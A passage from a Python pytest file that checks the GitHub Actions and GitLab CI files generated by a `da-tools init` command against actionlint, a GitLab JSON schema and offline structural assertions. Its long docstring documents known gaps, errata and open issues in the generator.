#!/usr/bin/env python3
"""Structural validation of the CI/CD artifacts `da-tools init` SHIPS (#1347).

WHY THIS FILE EXISTS
--------------------
`scripts/tools/ops/init_project.py` generated a GitHub Actions workflow whose
``apply`` block sat at column 0 — a TOP-LEVEL workflow key instead of a job.
GitHub rejects such a file *in its entirety*, so every customer who ran the
default `da-tools init` (`--ci` defaults to ``both``, and pressing Enter in the
interactive flow picks ``both`` too) got a workflow that never ran at all. All
three ``--deploy`` variants shipped that way.

⛔ The pre-existing tests did NOT lack a parser — that is the tempting and
wrong diagnosis. ``tests/ops/test_init_project.py`` already ran
``yaml.safe_load`` over the generated workflow, and already parametrized all
nine ``--ci`` × ``--deploy`` combinations. The file was *valid YAML*, ``jobs``
*was* present, and the files *were* created — so every one of those assertions
was true while the artifact was unusable. The gap was that nothing checked the
artifact against the schema of the system that consumes it, and every other
assertion was a substring match, which is indifferent to indentation.

So: hand the artifacts to the REAL validators.

WHAT THIS GUARD BUYS
--------------------
* GitHub Actions workflows → ``actionlint`` (the same engine and the same
  ``-shellcheck= -pyflakes=`` argument pinning the repo already uses on its own
  workflows via .pre-commit-config.yaml). It rejects the #1347 shape with
  ``unexpected key "apply" for "workflow" section``.
* GitLab CI pipelines → ``check-jsonschema --builtin-schema vendor.gitlab-ci``.
* Offline structural assertions that need no binary at all, so a runner missing
  both tools still gets the #1347 class caught (top-level key set, job names,
  GitLab stage references, and which files each ``--ci`` value may emit).
* Job REACHABILITY (#1356) — that every job has at least one event under which
  its own ``if:`` and its whole transitive ``needs`` closure can all hold. No
  linter checks this; see the section-3b header for the mechanic.

WHAT THIS GUARD DOES **NOT** BUY
--------------------------------
⛔ Read this before assuming a green run means the generated pipeline works.

* **It does not prove the commands inside can run.** actionlint validates
  workflow syntax and expression semantics, not the runner's software
  inventory. The concrete live counter-example: the ``argocd`` branch emits
  ``argocd app sync …`` on a bare ``ubuntu-latest`` runner, which has no
  ``argocd`` binary — that job fails at execution time and this file stays
  green. Tracked as issue #1350.
* **It does not build the generated kustomize tree.** ``--deploy kustomize``
  scaffolds ``kustomize/`` with the committed shards under
  ``kustomize/base/rendered/`` (#4477); the workflow's ``kustomize build`` step
  is never exercised HERE. It is exercised in
  ``tests/ops/test_generated_kustomize_build.py`` (issue #1349), which runs the
  pipeline's own build line against a real, pinned ``kustomize`` in the
  ``lint-rule-packs`` job (the README's re-split command is run in
  ``tests/ops/test_init_customer_instructions.py``).
* **It does not verify the portal preview's YAML matches the CLI's.** The portal
  wizard's sample workflow is a SEPARATE hand-written string; this file only
  proves it is a loadable workflow with no unreachable job. On the actionlint
  axis it already passed before this file existed (all three deploy branches),
  so that leg PINS THE STATUS QUO; on the #1356 reachability axis it was
  genuinely broken and is genuinely fixed here. Divergence between the two
  generators on every other YAML axis remains issue #1351.

  ⚠️ The wizard's OTHER claim — its file tree, i.e. which files ``init`` writes
  — *is* now held to the CLI, by section 5. That assertion was absent while an
  earlier version of this bullet said the portal was unchecked in general, and
  the gap it was hiding was live: the wizard promised ``kustomize/`` and
  ``argocd/`` for ``--deploy argocd`` and ``run_init`` writes neither.
* **It does not make ``--deploy argocd`` a working deployment.** Section 5 now
  stops the wizard from *claiming* files the CLI never writes, but the product
  gap underneath is untouched and is deliberately out of scope: ``run_init``
  gates every deployment artifact on ``deploy == 'kustomize'`` — with ONE
  exception this paragraph used to deny. ⛔ It previously said an argocd user
  gets ``conf.d/`` + CI files "and nothing else"; that was false, and false in a
  way this very PR should have caught, because the same PR taught
  ``_preview_files`` about the exception. GitOps Native Mode
  (``config_source='git'``) wrote ``kustomize/overlays/gitops/`` for ANY deploy
  method, including a dangling ``resources: [../../base]`` under helm/argocd;
  even under kustomize its git-sync patch targeted a Deployment the tree never
  contained. That mode is refused since #1349, so the exception is gone.

  Back to the argocd branch: it gets no Application manifest, and no
  ``kustomize/overlays/prod`` for one to point at (the tree
  ``docs/scenarios/gitops-ci-integration.md`` §3.3 tells them to target). The
  generated apply stage still runs ``argocd app sync dynamic-alerting``, which
  syncs an Application that was never scaffolded. Making the CLI emit it needs a
  ``repoURL`` the wizard never collects, i.e. a CLI-surface change — owner
  decision, same disposition as #1349/#1350. ``--deploy helm`` is in the same
  position (its apply reads an ``environments/prod/values.yaml`` that ``init``
  does not create).
* ⛔ **ERRATUM — the exemption previously written here was wrong, and wrong in a
  way worth keeping on the record.** It said: feeding the scaffolded `conf.d/`
  to `validate_config.py` "would start life green and stay green until some
  future schema change", and used that to justify not building the check. The
  measurement behind that sentence is broken: `validate_config`'s known-key set
  IS the sibling `_defaults.yaml` in the same directory, and `init` writes both
  from one catalog — so the probe carries its own fix and 100% bogus keys still
  pass 5/5. The right thing to measure is the REGISTRY identity, and at the
  time that guard would have opened 36 red (nginx / clickhouse / db2 scored
  zero against `threshold-registry.yaml`) — the opposite of what the exemption
  predicted. **A probe that cannot go red is not evidence of health; it is a
  broken instrument.** The defect itself (#1387) is fixed by #2134 and is not
  this file's to guard: ``init`` now takes its values from
  ``scaffold_tenant.RULE_PACKS`` (held equal to the registry by
  ``check_threshold_registry.py``), and ``check_threshold_reachability.py``'s
  written-keys face fails on any key ``init`` writes that no alert reads.
* **One coverage gap left open on purpose.** The wizard's third claim surface,
  `cicdGenerateInitCommand`, is checked only by substring in the portal suite;
  its five flags were verified against `_build_parser()` by hand and all exist,
  so a guard there starts green with no counterfactual to show for it. Worth
  building, not built here — this file's own history is that every guard added
  in a hurry shipped with one half of its mechanism missing.
* **The exit-code contract is now checked on the GitHub leg only.**
  `config_diff.py` exits 1 whenever there ARE changes (the `diff(1)`
  convention, codified by dev-rules #13), and both generated legs used to
  invoke it bare. A bare call cannot work: rc=1 is an ORDINARY outcome, so the
  stage failed on exactly the pull requests it exists to report on, and the
  comment step (which inherits an implicit `success()`) never ran. ⛔ Do NOT
  read this as "the job only runs when conf.d changed, so rc=1 was certain" —
  an earlier draft of this docstring said that, and it is wrong: the job also
  runs for `kustomize/` and `rule-packs/` edits, so **rc=0 is reachable and
  normal**. The always-empty baseline is what made every run report changes.
  The GitHub leg now captures the code and applies the contract that
  `docs/integration/gitops-deployment.md` already documented for consumers
  (0 skip / 1 report / 2 fail), the shape this platform's own
  `.github/workflows/config-diff.yaml` carried in its `Run config diff` step
  after it was burned by the same thing (that workflow was retired by #3258). The GitLab leg's job was REMOVED under #1358 (option C,
  owner-approved) and came back under issue 1444 with the same contract; see
  `test_generate_stage_body_is_pinned_on_both_legs`, which pins both bodies.
  ⛔ That deferral's original premise — "nothing loads the GitLab pipeline
  anyway" — NO LONGER HOLDS, and the test that used to pin it says the
  opposite now. `test_gitlab_deferral_premise_still_holds` asserted that NO
  root `.gitlab-ci.yml` is written; #1357 made `da-tools init` write one, so
  that test was renamed to `test_gitlab_root_shell_wires_the_pipeline` and
  its greenfield polarity INVERTED — it now asserts the root shell IS
  created and DOES `include:` the generated pipeline (its brownfield half,
  "an existing root file is left byte-identical", kept its polarity but
  changed meaning: tripwire → specification). Do not cite the old name; it
  is gone. ⚠️ Nor is there a bare invocation left to describe: wiring the
  pipeline up is exactly why the job came OUT rather than staying in.
  ⚠️ What is still NOT asserted anywhere: that a *consumer* honours the
  contract. Both guards in the blast-radius step ARE now observed — see
  `test_generated_blast_radius_step_honours_the_exit_contract`, which runs the
  shipped step against a `docker` stub across rc=0/1/2/125/137 with and
  without a report. What that stub cannot check is the half in front of it:
  whether the MOUNTS are right, and whether the real image actually exits the
  way this contract assumes. Those need a daemon and a published image.
* **Reachability is now asserted, on both legs (#1357, fixed).** It used not to
  be: the pipeline was written to ``.gitlab-ci.d/dynamic-alerting.yml``, GitLab
  auto-loads a root ``.gitlab-ci.yml`` only, and nothing generated one or told
  the customer to ``include:`` ours — so on their instance the whole file was
  inert while both validators, handed the path directly, were perfectly happy.
  "Valid pipeline" and "pipeline that runs" are different claims and only the
  first was asserted. ``da-tools init`` now also emits a root ``.gitlab-ci.yml``
  whose entire body is ``include: [local: .gitlab-ci.d/dynamic-alerting.yml]``,
  and ``test_generated_ci_config_is_reachable_or_ships_wiring`` holds the
  general property — every generated CI artifact is either at a location its
  platform auto-loads, or is wired in from one, or carries the wiring
  instructions itself — with a control case proving the classifier can say no.
  ⛔ What is still NOT checked: that GitLab resolves that ``local:`` include the
  way the docs say. That needs a real instance, same boundary as the
  ``exists:`` note below.
  ⚠️ **Consequence worth reading before touching the GitLab leg:** it is now
  REACHABLE, which is precisely why the blast-radius job was REMOVED from it
  rather than left in place — once loaded, its defects would have been
  customer-visible on every merge request. See the removal note on
  ``test_generate_stage_body_is_pinned_on_both_legs``.
* **It executes the shell of TWO steps, and reads the rest.** actionlint
  parses ``run:`` blocks (and could shell-check them, but that integration is
  pinned off — see the ``-shellcheck=`` note). The generate job's "Resolve base
  config snapshot" and "Config diff (blast radius)" steps are observed doing
  what they do; every other ``run:`` in this file — both apply legs, the
  validate stage, the whole GitLab pipeline — is still text-only, so a defect
  living in one of those is exactly as invisible today as #1358 was.

  Those two exceptions exist because reading was demonstrably not enough. The
  step it now runs used to carry TWO defects at once, and measuring mattered
  because fixing only the visible one changed nothing:

    1. ``actions/checkout@v4`` was generated with no ``fetch-depth``, so the
       runner had a depth-1 clone and the base commit object was simply
       absent. ``git show <base.sha>:conf.d`` therefore failed FIRST,
       short-circuiting the ``&&`` — the ``git archive | tar`` half never ran.
    2. Had it run, it would have failed too: it untarred into
       ``.output/base/`` while the preceding step created only ``.output``.

  Either way the ``||`` fallback swallowed it into an empty baseline and the
  step exited 0, so every PR reported every tenant as ADDED. Executing the
  step showed every state — including the one where the base commit and the
  config directory were both present — returning exit 0 with nothing
  extracted, which is what made #2 visible at all.

  Both are fixed on the GitHub leg (#1358). The GitLab leg carried the
  equivalent defects; its job was first REMOVED (#1358 option C: the
  published image had no ``git``), then restored under issue 1444 with
  ``git`` in the image and the GitHub leg's shape, and it is executed in
  ``test_generated_gitlab_blast_radius.py``.
  See ``test_generate_stage_body_is_pinned_on_both_legs``, and
  ``test_gitlab_root_shell_wires_the_pipeline``, which pins the wiring. ⛔ So does the portal
  wizard's preview generator, and worse (it passes ``--old-dir`` a path it
  never mounts); that divergence is #1351, and this change widens it.

  ⛔ This header deliberately does NOT restate what the GitLab leg's
  ``script:`` contains. It used to, and each time that body changed the prose
  here was left behind describing a job that no longer exists in that shape —
  a defect class no regex can guard, because the carrier is English. The single
  source for that leg's body is
  ``test_generate_stage_body_is_pinned_on_both_legs``, which asserts against the
  generated artifact; read it there.

  The PORTAL preview has its own, worse instance of the same class, also not
  fixed here: its "Compute blast radius" step mounts only ``conf.d`` yet passes
  ``config-diff --old-dir /data/conf.d.base``. Nothing ever creates that path
  and — unlike the CLI copy — there is no ``||`` fallback, so the step fails
  outright on a real runner. Both validators accept it because a `run:` block is
  opaque to them, which is precisely this boundary.
* **`lint-custom-rules`'s `exists: ["rule-packs/custom/"]` may never match, and
  this file now pins it.** The vendored GitLab schema describes ``exists`` as
  matching an existing **file**; a trailing-slash directory path matches no
  blob. The sibling ``changes:`` in the same rule spells the same tree as
  ``rule-packs/custom/**/*``, which suggests the directory form was meant as a
  "does this directory exist" check. If it never matches, the job is never
  created — and the failure-semantics argument written into the generator for
  that job is moot, with the dead rule now cemented by an exact pin.
  ⛔ NOT verified here: it needs a real GitLab instance, which nothing in this
  suite has. Stated rather than guessed at, and deliberately not "fixed" by
  changing the rule on a hunch — a pin over an unverified premise is the shape
  this file spent several rounds removing.
* **`CONFIG_DIR` can only ever be half-live, and that is structural.** The
  generated tool invocations honour it, but ``on.push.paths`` /
  ``on.pull_request.paths`` (GitHub) and ``rules.changes`` (GitLab) accept
  literals only — no expressions, no variables. ⛔ A third site this
  enumeration originally missed: the generated pre-commit hooks' ``files:``
  regex. An enumeration inside a stated boundary is itself a claim, and this
  one was incomplete — the same class of miss the boundary describes. ⚠️ It
  went stale a second way: the GitHub base-config step used to spell
  ``conf.d`` literally in ``git show``/``git archive``, and no longer does —
  that step now reads ``$CONFIG_DIR`` throughout, and ``git show`` is not in
  it at all. ⛔ The boundary itself is unchanged and is asserted from the
  artifact, not from this paragraph. So a customer
  who sets ``CONFIG_DIR: configs`` gets tools reading the right directory while
  the trigger filters match none of their files. The knob-reachability assertion
  above answers "is it read AT ALL", which this satisfies; it cannot answer "is
  it honoured everywhere", and no assertion here does. Renaming the config
  directory is therefore NOT supported by this generator, whatever the variable
  suggests.
* **The GitHub `apply` is gated on the EVENT, not on the ref.**
  ``workflow_dispatch`` says only that a human pressed Run; the branch is chosen
  in that dialog by anyone with write access, so the GitHub deploy remains
  dispatchable from an unmerged branch. The GitLab side is now pinned to the
  default branch, which makes the two DIFFERENT, not aligned — earlier wording
  here and in the generator claimed parity and was wrong. Closing it needs
  ``github.ref`` inside the job's ``if:``, and ``_EVENT_EQ_RE`` refuses ``&&``
  (measured: the natural fix turns tests red), so the evaluator has to grow first.
* **The GitLab `apply` has no dependency on validation, and this file does not
  ask for one.** The GitHub sibling is protected by ``needs: [validate]`` (see
  the #1356 reasoning below — losing that edge deploys an unvalidated config).
  The GitLab job declares no ``needs:`` at all, and stage ordering only orders
  jobs THAT EXIST: ``validate-config`` is ``changes:``-gated on this
  invocation's watched trees (``_init_ci_common._ci_trigger_trees``), so a push to the
  default branch touching only a file OUTSIDE them — a ``README.md``, a chart
  the customer keeps beside their config — creates a pipeline whose ONLY job is
  ``apply``: a manual production deploy with nothing having validated anything.
  ⚠️ The example here used to be ``kustomize/overlays/prod/``, and issue 1473's
  fix retired it: that tree is now in the watched set under ``--deploy
  kustomize``, so the old example would read as still-live while naming a path
  that DOES create ``validate-config``. The property is unchanged; only the
  witness moved. The trigger-scope guard added here constrains WHO can
  press the button and from which branch; it does not give the button a
  prerequisite. Adding one is a change to the customer's deploy flow (a
  ``needs:`` on a job that may not be created fails pipeline creation outright,
  so the real fix is to make validation unconditional on the default branch)
  and is deliberately left to its own change rather than folded in here.
* **``--deploy helm`` emits a step that reads a file this generator never
  writes.** Both the GitHub and GitLab helm branches run ``helm upgrade
  --install ... -f environments/prod/values.yaml``, and no code path creates
  ``environments/``. The customer's first apply dies on ``no such file or
  directory``. ⚠️ Still open, and issue 1473 did NOT close it: that fix put
  ``environments/**`` into both trigger faces so an edit to the file is seen,
  which is a separate property from the file existing (issue 1454 B). Section
  5b grades the trigger; nothing here asserts the values file is usable. Related and equally undisclosed until now: **no branch
  establishes cluster credentials at all** — there is no kubeconfig, no
  ``secrets.*`` reference, no cloud-auth action anywhere in the generated
  artifacts. Both validators pass regardless, because neither claim is about
  syntax.

BINARY ABSENCE POLICY
---------------------
Missing binary → ``skipif`` (dev hosts stay usable). But when the CI job that
INSTALLS the binary says so via ``VIBE_REQUIRE_ACTIONLINT`` /
``VIBE_REQUIRE_CHECK_JSONSCHEMA`` / ``VIBE_REQUIRE_NODE`` /
``VIBE_REQUIRE_SHELL_TOOLS``, a missing binary is a FAILURE — a regressed
install step must not silently turn this whole file into a green no-op.
The fourth of those covers ``git``/``bash``/``tar``, which are what the
execution-based tests need; ``ubuntu-latest`` ships them, so an absence is a
regressed runner image rather than an optional check. Same fail-closed pattern as ``VIBE_REQUIRE_VECTOR``
/ ``_HELM`` / ``_DOCKER`` in ``.github/workflows/ci.yml`` (see
``tests/helm/test_federation_store_namespace_guard.py`` for the test-side
precedent).

The dev container installs ``actionlint`` from the same pin as CI
(``.devcontainer/install-tools.sh``, toolchain/actionlint.env; #5052), so
``make dc-test`` runs the actionlint-gated tests too in a container built
since then; an older container skips them, with no ``VIBE_REQUIRE_*`` signal
(that flag is only set in CI).
"""
from __future__ import annotations

import ast
import functools
import itertools
import difflib
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
from pathlib import Path, PurePosixPath

import pytest
import yaml

_TESTS_DIR = Path(__file__).resolve().parents[1]
_REPO_ROOT = _TESTS_DIR.parent

# ⛔ Keep these as ONE literal path string each. scripts/tools/dx/verify_diff.py
# builds its source→test map by scanning test files for literal path strings; a
# `/ "scripts" / "tools"` split form registers this guard against NOTHING, so a
# change to the generator would not select it (the #1313 lesson).
_INIT_PROJECT = _REPO_ROOT / "scripts/tools/ops/init_project.py"
_PORTAL_GENERATORS = (
    _REPO_ROOT
    / "tools/portal/src/interactive/tools/cicd-setup-wizard/utils/generators.js"
)

sys.path.insert(0, str(_REPO_ROOT / "scripts" / "tools" / "ops"))
sys.path.insert(0, str(_TESTS_DIR / "ops"))

import init_project as ip  # noqa: E402
import _init_ci_common  # noqa: E402
import _init_ci_github  # noqa: E402
import _init_ci_gitlab  # noqa: E402
import _init_dry_run  # noqa: E402
import _init_generate  # noqa: E402
import _init_lang  # noqa: E402
import _init_pins  # noqa: E402
import _init_plan  # noqa: E402
import _init_precommit  # noqa: E402
import _init_summary  # noqa: E402
from test_init_project import CI_DEPLOY_COMBINATIONS  # noqa: E402
from _platform_fs import can_symlink, symlink_or_skip  # noqa: E402
sys.path.insert(0, str(_TESTS_DIR))
from _tree import repo_files  # noqa: E402
from _pysource import parse_py  # noqa: E402
import _helm as _helm_cli  # noqa: E402
from _workflow_steps import load_workflow  # noqa: E402


# ============================================================
# ── Binary discovery + fail-closed guards ──
# ============================================================

_ACTIONLINT = shutil.which("actionlint")
_CHECK_JSONSCHEMA = shutil.which("check-jsonschema")
_NODE = shutil.which("node")
# Resolved on PATH, not passed bare (#2560, same as #2328): on Windows
# CreateProcess searches System32 before PATH, so a bare "bash" is WSL's.
_BASH = shutil.which("bash") or "bash"

_needs_actionlint = pytest.mark.skipif(
    _ACTIONLINT is None, reason="actionlint not on PATH")
_needs_check_jsonschema = pytest.mark.skipif(
    _CHECK_JSONSCHEMA is None, reason="check-jsonschema not on PATH")
_needs_node = pytest.mark.skipif(_NODE is None, reason="node not on PATH")


def test_generator_sources_exist() -> None:
    """Both generators must still be where this file says they are.

    Also keeps ``_INIT_PROJECT`` / ``_PORTAL_GENERATORS`` referenced: those two
    literal path strings are what registers this guard in
    verify_diff's text_map, so an "unused constant" cleanup
    would quietly stop a change to either generator from selecting this test.
    """
    for p in (_INIT_PROJECT, _PORTAL_GENERATORS):
        assert p.is_file(), f"missing {p}"


def test_shell_tools_present_when_required() -> None:
    """Fail-closed guard for the tests here that EXECUTE a generated step.

    ``test_generated_baseline_step_...`` and
    ``test_generated_blast_radius_step_honours_the_exit_contract`` both carry
    a ``skipif`` on ``_SHELL_TOOLS``, which keeps dev hosts usable — but they
    are also the only evidence in this file that is not a reading of the text,
    so they are the last things that should be allowed to vanish quietly.
    ``ubuntu-latest`` ships all three: an absence there means the runner image
    regressed, not that the check became optional.

    ⛔ The count is deliberately not written as a number here. Every singular
    phrasing of it ("the ONE test that executes…") went stale the moment the
    second executing test landed, in four separate files, and a regex sweep for
    the phrasing missed two more instances inside this very docstring because
    they put the verb after the noun. Name the tests or say "the tests"; do not
    count them in prose.
    """
    if os.environ.get("VIBE_REQUIRE_SHELL_TOOLS") == "1":
        missing = [t for t in _SHELL_TOOLS if shutil.which(t) is None]
        assert not missing, (
            f"VIBE_REQUIRE_SHELL_TOOLS=1 but {missing} not on PATH — the "
            "tests that execute a generated step would have skipped silently."
        )


def test_actionlint_present_when_required() -> None:
    """Fail-closed guard against silent disarmament of the GitHub leg."""
    if os.environ.get("VIBE_REQUIRE_ACTIONLINT") == "1":
        assert _ACTIONLINT is not None, (
            "VIBE_REQUIRE_ACTIONLINT=1 but no `actionlint` on PATH — the "
            "GitHub Actions assertions in this file would have skipped "
            "silently. Check the 'Install actionlint' step in ci.yml."
        )


def test_check_jsonschema_present_when_required() -> None:
    """Fail-closed guard against silent disarmament of the GitLab leg."""
    if os.environ.get("VIBE_REQUIRE_CHECK_JSONSCHEMA") == "1":
        assert _CHECK_JSONSCHEMA is not None, (
            "VIBE_REQUIRE_CHECK_JSONSCHEMA=1 but no `check-jsonschema` on PATH "
            "— the GitLab CI assertions in this file would have skipped "
            "silently. It is installed by this job's pip install step."
        )


def test_node_present_when_required() -> None:
    """Fail-closed guard against silent disarmament of the portal-preview leg."""
    if os.environ.get("VIBE_REQUIRE_NODE") == "1":
        assert _NODE is not None, (
            "VIBE_REQUIRE_NODE=1 but no `node` on PATH — the portal CI/CD "
            "wizard preview would never be validated."
        )


# ============================================================
# ── The combination matrix (DERIVED, with an independent floor) ──
# ============================================================

def _cli_choices(dest: str) -> tuple[str, ...]:
    """Read an argument's `choices` off the real parser.

    Derived, not transcribed: a fourth `--deploy` method becomes a validated
    combination the moment it is added to the CLI.
    """
    parser = ip._build_parser()
    for action in parser._actions:
        if action.dest == dest:
            assert action.choices, f"--{dest} has no choices to derive from"
            return tuple(action.choices)
    raise AssertionError(f"no --{dest} argument on the init_project parser")


CI_CHOICES = _cli_choices("ci")
DEPLOY_CHOICES = _cli_choices("deploy")
MATRIX = sorted(itertools.product(CI_CHOICES, DEPLOY_CHOICES))

# Which artifact each `--ci` value is allowed to emit (mirrors run_init).
_EMITS_GITHUB = {"github", "both"}
_EMITS_GITLAB = {"gitlab", "both"}

GH_COMBOS = [c for c in MATRIX if c[0] in _EMITS_GITHUB]
GL_COMBOS = [c for c in MATRIX if c[0] in _EMITS_GITLAB]

_GH_WORKFLOW = Path(".github") / "workflows" / "dynamic-alerting.yaml"
_GL_PIPELINE = Path(".gitlab-ci.d") / "dynamic-alerting.yml"

# Every GitLab key that can carry shell, per GitLab's own schema. At module
# scope so the guard and its control cannot drift onto different key sets.
_SHELL_KEYS = ("before_script", "script", "after_script")


def _shell_text(body: dict) -> str:
    """All shell in a GitLab job body, as one string.

    ⛔ GitLab accepts these keys as a SCALAR as well as a list, and iterating a
    `str` yields CHARACTERS — `body.get(key, [])` on `script: apk add git`
    joins to `a p k   a d d   g i t`, so a substring test for `config-diff`
    passes and `\\bgit\\b` matches nothing. A job re-introduced in scalar form
    would walk straight past the assertions that exist to stop exactly that
    (#1358). Normalising in ONE place that both the guard and its control call
    is what makes the bypass unrepresentable rather than merely fixed at the
    one call site a reviewer happened to look at.
    """
    def _lines(value):
        if value is None:
            return []
        return value if isinstance(value, list) else [value]

    return " ".join(
        str(line) for key in _SHELL_KEYS for line in _lines(body.get(key))
    )


def test_the_shell_join_is_not_defeated_by_a_scalar_script() -> None:
    """⛔ Control for `_shell_text`. Without it the GitLab guard is bypassable.

    Measured on the version that used `body.get(key, [])`: a job written with
    a SCALAR `script:` slipped past both the `config-diff` and the `\\bgit\\b`
    assertions. Reverting the normaliser left every test green — the repository
    had NO control over that fix at all. This is it.

    Both forms carry the same two forbidden tokens, so a normaliser that
    silently drops a form shows up here as a green that should be red.
    """
    scalar = {"script": "apk add --no-cache git && config-diff --old-dir /tmp"}
    listed = {"script": ["apk add --no-cache git",
                         "config-diff --old-dir /tmp"]}
    for label, body in (("scalar", scalar), ("list", listed)):
        text = _shell_text(body)
        assert "config-diff" in text, (
            f"a {label} `script:` hid `config-diff` from the join — the "
            f"GitLab guard would pass a re-introduced job.\n{text!r}")
        assert re.search(r"\bgit\b", text), (
            f"a {label} `script:` hid `git` from the join.\n{text!r}")

    # Anti-vacuity: the join must still be able to say NO, or the assertions
    # above would hold for any implementation returning a constant containing
    # both tokens.
    assert "config-diff" not in _shell_text({"script": ["echo hi"]})
    assert _shell_text({}) == ""
    # `before_script` / `after_script` too — narrowing the key set is the other
    # way this guard has been defeated before.
    assert "git" in _shell_text({"before_script": "apk add git"})
    assert "git" in _shell_text({"after_script": ["apk add git"]})
# #1357 — the root shell. Written ONLY when the target repo has no root
# `.gitlab-ci.yml`; every fixture here initialises into an empty directory, so
# in this file it is unconditional for the gitlab-emitting combinations. The
# brownfield case has its own phase in
# `test_gitlab_root_shell_wires_the_pipeline`.
_GL_ROOT_SHELL = Path(".gitlab-ci.yml")


def test_matrix_matches_the_independent_hand_written_floor() -> None:
    """⛔ The anti-vacuity floor. Do not "simplify" this away.

    ``MATRIX`` is derived from the parser; ``CI_DEPLOY_COMBINATIONS`` is the
    hand-written list in ``tests/ops/test_init_project.py``. Comparing the two
    is the only reason the derivation is safe: if a ``--deploy`` choice were
    dropped from the CLI, a purely derived matrix would just parametrize fewer
    cases and every test below would still pass — pytest treats an EMPTY
    parametrize set as a skip and exits 0. Two independent sources make that
    shrinkage red instead of invisible, and make adding a fourth deploy method
    a deliberate two-file edit.

    The subset floors matter for the same reason: ``GH_COMBOS`` / ``GL_COMBOS``
    drive the binary-backed tests, so an empty subset would silently retire
    them.
    """
    assert set(MATRIX) == {tuple(c) for c in CI_DEPLOY_COMBINATIONS}, (
        f"parser-derived matrix {sorted(MATRIX)} disagrees with the hand-written "
        f"list in tests/ops/test_init_project.py "
        f"{sorted(tuple(c) for c in CI_DEPLOY_COMBINATIONS)}. Update BOTH — one "
        f"of them is the anti-vacuity floor for the other."
    )
    # ⚠️ 9 / 6 / 6 before `--deploy argocd` was retired (#1351): 3 ci x 3 deploy,
    # with 2 of the 3 ci values emitting each leg. Now 3 x 2. ⛔ These numbers are
    # the "did the matrix collapse" tripwire, so they track the product of the
    # two choice sets — lowering one to clear a red is how the tripwire gets
    # disarmed, and the equality above is what forces the two-file edit first.
    assert len(MATRIX) >= 6, f"only {len(MATRIX)} combinations — matrix collapsed"
    assert len(GH_COMBOS) >= 4, f"only {len(GH_COMBOS)} GitHub-emitting combinations"
    assert len(GL_COMBOS) >= 4, f"only {len(GL_COMBOS)} GitLab-emitting combinations"


# ============================================================
# ── Generation: the REAL writer, once per combination ──
# ============================================================

@pytest.fixture(scope="module")
def generated(tmp_path_factory) -> dict[tuple[str, str], Path]:
    """Run ``run_init`` (the real write path) once per combination.

    ⛔ Deliberately NOT calling ``_gen_github_actions`` / ``_gen_gitlab_ci``
    directly: half the contract under test is *which files get written where*.
    A dispatch bug that emits a GitLab pipeline under ``--ci github`` is
    invisible to a generator-level test and caught here.
    """
    out: dict[tuple[str, str], Path] = {}
    for ci, deploy in MATRIX:
        target = tmp_path_factory.mktemp(f"init-{ci}-{deploy}")
        _init_generate.run_init(
            {
                "ci": ci,
                "deploy": deploy,
                "rule_packs": ["mariadb"],
                "tenants": ["db-a"],
                "namespace": "monitoring",
                # ⛔ The constant, never the literal. Spelled out here, this
                # fixture kept generating the OLD image after a bump while
                # every assertion below went on comparing against the same
                # stale string — a guard that grades its own copy. #1351's
                # image row is exactly that shape one level out.
                "da_tools_image": _init_pins.DA_TOOLS_IMAGE,
            },
            str(target),
        )
        out[(ci, deploy)] = target
    return out


def _run(cmd: list[str]) -> subprocess.CompletedProcess:
    return subprocess.run(
        cmd, capture_output=True, text=True, encoding="utf-8",
        errors="replace", timeout=180,
    )


# ============================================================
# ── 1. GitHub Actions: the real linter ──
# ============================================================

@_needs_actionlint
@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_generated_github_workflow_passes_actionlint(generated, ci, deploy) -> None:
    """The artifact must satisfy the schema of the system that consumes it.

    ``-shellcheck=`` / ``-pyflakes=`` are pinned OFF for the same reason
    .pre-commit-config.yaml pins them off: those optional integrations run
    "if installed", so leaving them implicit produces different findings on a
    Windows dev host than on an ubuntu runner.
    """
    path = generated[(ci, deploy)] / _GH_WORKFLOW
    proc = _run([_ACTIONLINT, "-shellcheck=", "-pyflakes=", str(path)])
    assert proc.returncode == 0, (
        f"actionlint rejected the workflow generated by "
        f"`da-tools init --ci {ci} --deploy {deploy}` — GitHub would refuse to "
        f"load it:\n{proc.stdout}\n{proc.stderr}"
    )


# ============================================================
# ── 2. GitLab CI: the real schema validator ──
# ============================================================

@_needs_check_jsonschema
@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
@pytest.mark.parametrize(
    "artifact", [_GL_PIPELINE, _GL_ROOT_SHELL], ids=["pipeline", "root-shell"],
)
def test_generated_gitlab_pipeline_passes_schema(
    generated, ci, deploy, artifact,
) -> None:
    """``--regex-variant nonunicode`` matches GitLab's own RE2 flavour; the
    ``gitlab-ci`` data transform resolves the ``!reference`` tags the vendored
    schema expects.

    ⛔ BOTH emitted files, not just the big one (#1357). The root shell is the
    document GitLab actually parses; the pipeline it includes is reached only
    if that parse succeeds, so validating the included file alone grades the
    half that runs second. It is four lines and three of them are comments,
    which is exactly the kind of file whose validation gets skipped as
    obviously fine — `include:` alone is a legal pipeline per the schema, and
    that is a fact worth having asserted rather than assumed.
    """
    path = generated[(ci, deploy)] / artifact
    proc = _run([
        _CHECK_JSONSCHEMA,
        "--builtin-schema", "vendor.gitlab-ci",
        "--data-transform", "gitlab-ci",
        "--regex-variant", "nonunicode",
        str(path),
    ])
    assert proc.returncode == 0, (
        f"check-jsonschema rejected {artifact.as_posix()} generated by "
        f"`da-tools init --ci {ci} --deploy {deploy}`:\n"
        f"{proc.stdout}\n{proc.stderr}"
    )


# ============================================================
# ── 3. Offline structure (no binary required) ──
# ============================================================

# ⚠️ PyYAML implements YAML 1.1, where the bare key `on:` is a BOOLEAN, so the
# workflow's trigger block parses as the Python key `True`, not `"on"`. That is
# correct behaviour for a 1.1 parser and GitHub (YAML 1.2) reads the same file
# as `"on"` — so this is asserted as-is rather than "fixed" by quoting the key
# in the generator or post-processing the parse result.
_EXPECTED_GH_TOP_LEVEL = {"name", True, "env", "jobs", "permissions"}
_EXPECTED_GH_JOBS = {"validate", "generate", "apply"}

# GitLab top-level keywords that are configuration, not jobs.
# https://docs.gitlab.com/ee/ci/yaml/#keywords
#
# This IS an enumeration, which is normally the wrong shape for a guard — so
# note which way each error falls. Too WIDE (a job name accidentally listed
# here) would silently shrink the job set, which the exact `set(jobs) ==
# _EXPECTED_GL_JOBS` assertion below catches. (This used to point at a
# `len(jobs) >= 4` floor; the equality replaced it and the reference went
# stale — the protection moved, it did not disappear.)
#
# ⛔ Too NARROW used to be the unsafe direction, and the comment here claimed
# otherwise. It said a missing global keyword "misreads config as a job and
